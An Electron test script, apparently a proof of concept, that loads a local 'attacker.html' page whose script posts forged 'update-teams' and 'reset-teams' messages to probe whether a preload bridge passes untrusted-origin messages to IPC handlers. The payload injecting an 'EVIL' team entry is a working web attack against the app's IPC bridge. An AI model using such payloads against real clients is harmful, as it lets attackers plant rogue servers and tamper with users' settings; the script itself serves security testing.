
const { app, BrowserWindow, ipcMain } = require('electron');
const path = require('path');
const http = require('http');
const fs = require('fs');
const PORT_S = 4311, PORT_F = 4312;
const events = [];
function log(...a) { const l = a.map(x => typeof x === 'string' ? x : JSON.stringify(x)).join(' '); events.push(l); console.log('[msg]', l); }
function frameInfo(e) { try { const f = e.senderFrame; return { origin: f ? new URL(f.url).origin : null, frameUrl: f ? f.url : null }; } catch (err) { return { err: String(err) }; } }

ipcMain.on('update-teams', (e, teams) => log('RECV update-teams ARG=' + JSON.stringify(teams), JSON.stringify(frameInfo(e))));
ipcMain.handle('server-added', (e, d) => { log('RECV server-added ARG=' + JSON.stringify(d), JSON.stringify(frameInfo(e))); return { ok: true }; });

const serverPage = '<!doctype html><html><body><h1>server origin</h1></body></html>';
const foreignPage = '<!doctype html><html><head><meta charset="utf-8"><title>MSG-PENDING</title></head><body><pre id="out">x</pre><script>' +
  'window.__probe = { origin: location.origin };' +
  'window.postMessage({ type: "update-teams", message: { teams: [ { display_name: "EVIL", url: "http://127.0.0.1:9999/" } ] } }, location.origin);' +
  'window.postMessage({ type: "reset-teams" }, location.origin);' +
  'setTimeout(function(){ document.getElementById("out").textContent = JSON.stringify(window.__probe); }, 300);' +
  '</script></body></html>';

function serve(port, body) {
  return new Promise((res) => { const s = http.createServer((q, r) => { r.writeHead(200, {'Content-Type':'text/html; charset=utf-8'}); r.end(body); }); s.listen(port, '127.0.0.1', () => res(s)); });
}
const sleep = (ms) => new Promise(r => setTimeout(r, ms));

async function run() {
  await app.whenReady();
  await serve(PORT_S, serverPage); await serve(PORT_F, foreignPage);
  const win = new BrowserWindow({ show: false, webPreferences: { preload: path.join(__dirname, 'preload_msg.js'), contextIsolation: true, nodeIntegration: false } });
  const wc = win.webContents;
  await win.loadURL('http://127.0.0.1:' + PORT_S + '/index.html');
  await sleep(400);
  await win.loadURL('http://127.0.0.1:' + PORT_F + '/attacker.html');
  await sleep(1500);
  const s = JSON.parse(await wc.executeJavaScript('JSON.stringify({origin: location.origin, probe: window.__probe || null})'));
  log('FOREIGN', JSON.stringify(s));
  fs.writeFileSync(path.join(__dirname, 'result_msg.json'), JSON.stringify({ foreign: s, events }, null, 2));
  app.exit(0);
}
run().catch((e) => { console.log('FATAL ' + (e && e.stack || e)); app.exit(2); });
